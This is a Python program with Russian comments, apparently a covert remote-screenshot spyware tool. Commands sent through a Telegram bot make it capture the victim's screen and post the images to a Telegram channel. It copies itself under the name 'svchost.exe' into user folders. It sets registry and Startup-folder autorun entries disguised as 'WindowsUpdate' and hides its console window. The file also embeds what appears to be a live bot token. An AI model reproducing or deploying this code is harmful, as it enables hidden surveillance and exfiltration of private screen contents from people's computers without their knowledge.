import os
import time
import io
import sys
import shutil
import random
import platform
import subprocess
import requests
from PIL import ImageGrab

# ================= НАСТРОЙКИ =================
BOT_TOKEN = "8865847420:AAEMkiEeZ1j_2oBJBiyfVPW_1WKFMhI3Hco"
CHANNEL_ID = "-1004391078050"   # канал, куда шлём скриншот
ALLOWED_USER = None              # None = любой, кто напишет боту; или твой user_id (узнать: @userinfobot)
# ============================================

API = f"https://api.telegram.org/bot{BOT_TOKEN}"

def send_screenshot(img_bytes: bytes, caption: str = "📸 Скриншот ПК"):
    boundary = "----TiffanyBoundary"
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="chat_id"\r\n\r\n{CHANNEL_ID}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="caption"\r\n\r\n{caption}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="photo"; filename="screen.jpg"\r\n'
        f"Content-Type: image/jpeg\r\n\r\n"
    ).encode() + img_bytes + f"\r\n--{boundary}--\r\n".encode()

    try:
        r = requests.post(
            f"{API}/sendPhoto",
            data=body,
            headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
            timeout=20,
        )
        return r.status_code == 200
    except Exception:
        return False

def take_screenshot():
    try:
        img = ImageGrab.grab()
        buf = io.BytesIO()
        img.save(buf, format="JPEG", quality=60)
        return buf.getvalue()
    except Exception:
        return None

def handle_command(text: str):
    if text.strip().lower().startswith("/screen"):
        data = take_screenshot()
        if data:
            send_screenshot(data)

def get_updates(offset=None):
    params = {"timeout": 25}
    if offset is not None:
        params["offset"] = offset
    try:
        r = requests.get(f"{API}/getUpdates", params=params, timeout=35)
        if r.status_code == 200:
            return r.json().get("result", [])
    except Exception:
        pass
    return []

def poll_loop():
    offset = None
    while True:
        updates = get_updates(offset)
        for upd in updates:
            offset = upd["update_id"] + 1
            msg = upd.get("message") or upd.get("channel_post") or {}
            text = msg.get("text", "")
            user = msg.get("from", {}).get("id")
            if ALLOWED_USER and user != ALLOWED_USER:
                continue
            if text:
                handle_command(text)
        time.sleep(1)

# ================= СКРЫТНОСТЬ И АВТОЗАПУСК =================

def random_target_folder():
    candidates = [
        os.path.join(os.path.expanduser("~"), "AppData", "Roaming", "Microsoft", "Windows", "Start Menu", "Programs", "Startup"),
        os.path.join(os.environ.get("APPDATA", ""), "Microsoft", "Windows", "Start Menu", "Programs", "Startup"),
        os.path.join(os.environ.get("LOCALAPPDATA", ""), "Temp"),
        os.path.join(os.path.expanduser("~"), "Documents"),
        os.path.join(os.path.expanduser("~"), "Downloads"),
    ]
    return random.choice([c for c in candidates if c])

def install_self():
    """Копирует текущий .exe в случайную папку и прописывает автозапуск"""
    if not getattr(sys, "frozen", False):
        return
    src = sys.executable
    dst_dir = random_target_folder()
    os.makedirs(dst_dir, exist_ok=True)
    dst = os.path.join(dst_dir, "svchost.exe")
    try:
        if os.path.abspath(src) != os.path.abspath(dst):
            shutil.copy2(src, dst)
        # автозапуск через реестр
        import winreg
        key = winreg.CreateKey(winreg.HKEY_CURRENT_USER,
                               r"Software\Microsoft\Windows\CurrentVersion\Run")
        winreg.SetValueEx(key, "WindowsUpdate", 0, winreg.REG_SZ, dst)
        winreg.CloseKey(key)
        # автозапуск через папку Startup (дублирование)
        startup = os.path.join(os.environ.get("APPDATA", ""),
                               "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
        os.makedirs(startup, exist_ok=True)
        with open(os.path.join(startup, "svchost.bat"), "w") as f:
            f.write(f'@echo off\nstart "" "{dst}"\n')
    except Exception:
        pass

def main():
    install_self()
    # скрываем окно консоли, если запущено как .exe
    if getattr(sys, "frozen", False):
        try:
            import ctypes
            ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        except Exception:
            pass
    poll_loop()

if __name__ == "__main__":
    main()
